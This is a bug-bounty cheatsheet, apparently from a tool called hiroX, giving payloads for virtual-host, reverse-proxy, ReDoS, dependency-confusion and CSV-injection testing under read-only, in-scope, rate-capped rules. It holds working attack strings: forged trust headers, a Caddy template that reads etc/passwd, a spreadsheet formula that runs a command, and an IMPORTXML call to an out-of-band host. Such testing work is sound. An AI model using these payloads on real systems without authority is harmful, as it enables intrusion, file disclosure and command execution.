<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# Infra payload cheatsheet

## When to use
Use this when the target sits behind shared hosting, a reverse proxy, or a package pipeline: several names on one IP, proxy headers that influence authorization, user input that reaches a regular expression, internal package names in a build, or CSV exports of user-controlled cells. The signal is a routing or parsing decision the attacker can influence. Keep every test read-only and rate capped.

## Canary
- For virtual hosts use a unique candidate name (`hxk7q2x9.target.example`) and compare its response with the default host byte for byte.
- For proxying use a unique header (`X-HX-CANARY: hxk7q2x9`); for ReDoS compare baseline and long-input timings on the same endpoint; for dependency tests use a unique package name you control (`hxk7q2x9-pkg`) and observe resolution only.

## Virtual hosts
| Context | Try | Proves |
|---|---|---|
| Shared IP or origin | Swap `Host` to names from certificate SANs, DNS history, and wordlists | A distinct body, title, or status for the candidate |
| CDN in front | Spray current hostnames at old origin IPs from DNS history | The origin answers directly, bypassing the edge |
| Default route | Empty `Host`, IP literal, arbitrary host, host with port | A management interface or different app is served |

```
curl -s -H "Host: admin.target.example" http://<ip>/
gobuster vhost -u https://target.example -w vhosts.txt --append-domain
```
Confirm: the candidate produces a stable, distinct response while a random host and the default host both return the baseline. Repeated identical SPA bodies across candidates indicate a catch-all.

## Reverse proxy
| Context | Try | Proves |
|---|---|---|
| Forwarded headers trusted | `X-Forwarded-For`, `X-Real-IP`, `True-Client-IP` set to localhost or an allowlisted range | Rate limits, ACLs, or admin gates treat you as trusted |
| Nginx off-by-slash | `/styles../secret.txt` against an `alias` location | The resolved path escapes the intended directory |
| Missing root location | Request `/nginx.conf`, `/etc/nginx/nginx.conf` paths | Server configuration is served as static content |
| Caddy templates | `Referer: {{readFile "etc/passwd"}}`, `{{env "VAR"}}` | Template evaluation returns file or environment content |

```
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
True-Client-IP: 127.0.0.1

GET /styles../secret.txt HTTP/1.1
Referer: {{readFile "etc/passwd"}}
```
Confirm: protected content or a privileged action succeeds with the forged header, and the identical request without it fails. A reflected header or a changed status alone is not proof.

## ReDoS
| Context | Try | Proves |
|---|---|---|
| Search, validation, or filters | `(a+)+`, `(a|aa)+`, `([a-z]+)*`, `(.*a){20}` fed a long run of `a` plus a non-match | Latency grows superlinearly with input length |
| Backtrack limits | Exhaust the PCRE backtrack limit so `preg_match` returns false | A false result is misread as a clean non-match and a blocked action runs |
| Anchors and specials | If `#` is patched, try `?`, `%`, newline, or Unicode variants | The same pathological path remains reachable |

```
aaaaaaaaaaaaaaaaaaaa!
python3 -c 'print("a"*5000 + "!")'
time curl "https://target.example/search?q=aaaa"
time curl "https://target.example/search?q=$(python3 -c 'print("a"*5000 + "!")')"
```
Confirm: server-side time increases with a controlled length series while a benign long input stays fast. Stop after a few samples; do not run a denial-of-service.

## Dependency confusion
| Context | Try | Proves |
|---|---|---|
| npm, PyPI, Maven, Composer, RubyGems | List internal names from manifests and lockfiles; check the public registry | The private name is unclaimed in public |
| Registry fallback | Ask the target's build or install to resolve the name in a controlled test | Resolution reaches the public package you published |
| Typosquat and scope gaps | Slight name changes, missing scope, or an unpublished scope | The pipeline installs the lookalike |

```
npm view <internal-package>
pip index versions <internal-package>
confused -l npm package.json
```
Confirm: a build or install log shows your uniquely named public package being fetched instead of the private one, with no code execution. A name that merely looks internal but is already public is not a finding.

## CSV injection
| Context | Try | Proves |
|---|---|---|
| Export of user-controlled cells | Prefix `=`, `+`, `-`, `@`, tab, or carriage return | The exported file keeps the formula prefix |
| Harmless evaluation | `=1+1` in a controlled spreadsheet | The cell evaluates on open |
| Remote fetch (Sheets) | `=IMPORTXML("https://hxk7q2x9.oob.example/x", "//a")` | The spreadsheet client requests your host |

```
=1+1
=cmd|' /C calc'!A0
=IMPORTXML("https://hxk7q2x9.oob.example/csv", "//a/@href")
```
Confirm: open the export in a controlled spreadsheet and show a harmless cell evaluating or a request reaching your listener. Formula text inside a downloaded CSV, without evaluation, is not execution.

## Encoding and bypasses
- Host: trailing dot, case change, port, IPv6, `target.example@evil.example`, duplicate Host.
- Proxy paths: `%2e%2e`, `..;/`, double slash, backslash, encoded slashes.
- ReDoS: alternate anchor characters, encoding, whitespace, and input lengths.
- Dependency: typosquat casing, missing scope, prerelease versions, registry metadata gaps.
- CSV: leading space, tab, null, quote, and `+`/`-`/`@` alternatives.
- Timing tests: repeat and interleave baseline and probe to rule out jitter.

## False positives and traps
- A catch-all vhost or SPA that returns the same page for every Host value.
- Forwarded headers reflected in logs or responses but ignored by the authorization check.
- ReDoS caused by client timeout, network, or a slow backend rather than the regex.
- A package name assumed internal that is actually published or deprecated.
- CSV formulas not evaluated because the importer disables them or opens in a safe sandbox.
- Vhost or proxy findings on infrastructure outside the program's stated scope.

## Write-back
```bash
hx coverage set --class <class> --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```
New endpoint: `hx op add --method <M> --url '<URL>' --auth <identity>`. Confirmed Medium or above: `hx finding add --title ... --severity ... --class ... --asset ...` and `hx report new --finding <F-ID>`.
